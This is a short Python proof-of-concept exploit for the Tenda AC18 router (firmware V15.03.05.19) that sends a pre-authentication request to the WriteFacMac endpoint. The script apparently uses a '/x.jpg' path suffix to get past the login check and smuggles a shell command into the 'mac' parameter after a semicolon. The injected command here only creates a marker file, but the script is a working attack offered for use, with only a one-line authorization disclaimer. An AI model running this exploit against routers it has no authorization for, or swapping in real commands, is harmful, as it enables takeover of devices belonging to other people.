#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth command injection via WriteFacMac.

Only use against a device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
payload = "00:11:22:33:44:55;touch /tmp/ac18-facmac;"
q = urllib.parse.urlencode({"mac": payload})
with urllib.request.urlopen(f"{BASE}/goform/WriteFacMac/x.jpg?{q}", timeout=10) as r:
    print(r.status, r.read(120))
